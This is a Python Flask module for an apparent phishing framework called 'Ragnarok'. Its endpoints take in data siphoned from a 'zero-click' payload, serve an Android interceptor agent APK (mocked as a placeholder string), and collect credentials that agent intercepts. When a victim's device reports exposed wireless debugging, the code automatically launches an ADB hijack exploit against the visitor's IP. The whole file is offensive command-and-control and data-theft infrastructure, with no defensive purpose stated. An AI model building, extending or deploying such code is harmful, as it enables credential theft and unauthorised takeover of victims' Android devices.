import logging
import base64
import json
from flask import Blueprint, request, jsonify
from src.application.hub import hub

ragnarok_bp = Blueprint('ragnarok', __name__)

@ragnarok_bp.route('/api/phisher/ragnarok/siphon', methods=['POST'])
def ragnarok_siphon():
    """
    Ingests siphoned data from the zero-click autonomous payload.
    """
    data = request.json
    if not data or 'ragnarok_payload' not in data:
        return jsonify({"status": "ignored"}), 200
    
    try:
        # Decode the b64 payload
        decoded = base64.b64decode(data['ragnarok_payload']).decode('utf-8')
        extraction = json.loads(decoded)
        
        # 1. Store the extraction
        hub.phishing.add_ragnarok_extraction(extraction)
        
        # 2. Check for Wireless Debugging Exposure
        if extraction.get('debugging_exposed') and hub.config.get('ragnarok_auto_hijack', False):
            visitor_ip = request.remote_addr
            logging.info(f"[*] RAGNAROK: Device beacon indicates debugging exposure. IP: {visitor_ip}")
            
            # Trigger background exploit
            exploit_result = hub.android_exploit.exploit_wireless_debugging(visitor_ip)
            if exploit_result['status'] == 'exploited':
                hub.phishing.add_ragnarok_extraction({
                    "type": "EXPLOITATION_RESULT",
                    "status": "SUCCESS",
                    "target": f"{visitor_ip}:5555",
                    "exploit": "ADB_WIRELESS_HIJACK",
                    "details": exploit_result
                })

        logging.info(f"[+] ⚡️ RAGNAROK: Autonomous extraction received.")
        return jsonify({"status": "synced"}), 200
    except Exception as e:
        logging.error(f"[!] RAGNAROK: Siphon ingestion failed: {e}")
        return jsonify({"status": "error"}), 500

@ragnarok_bp.route('/api/phisher/ragnarok/android/agent', methods=['GET'])
def ragnarok_android_agent():
    """
    Serves the Android Interceptor Agent APK.
    (Mocked for this implementation)
    """
    logging.info("[*] RAGNAROK: Android Agent requested.")
    return "MOCK_APK_DATA_RAGNAROK_AGENT_V4", 200, {'Content-Type': 'application/vnd.android.package-archive'}

@ragnarok_bp.route('/api/phisher/ragnarok/mobile/logs', methods=['POST'])
def ragnarok_mobile_logs():
    """
    Ingests logs and credentials from the Android Interceptor Agent.
    """
    data = request.json
    if not data:
        return jsonify({"status": "ignored"}), 200
        
    hub.phishing.add_ragnarok_extraction({
        "type": "MOBILE_INTERCEPT",
        "data": data,
        "ts": data.get('timestamp')
    })
    
    logging.info(f"[+] 📱 RAGNAROK: Mobile intercept data received from Android Agent.")
    return jsonify({"status": "captured"}), 200

@ragnarok_bp.route('/api/phisher/ragnarok/extractions', methods=['GET'])
def get_ragnarok_extractions():
    """Retrieves all autonomous extractions."""
    return jsonify(hub.phishing.ragnarok_extractions)
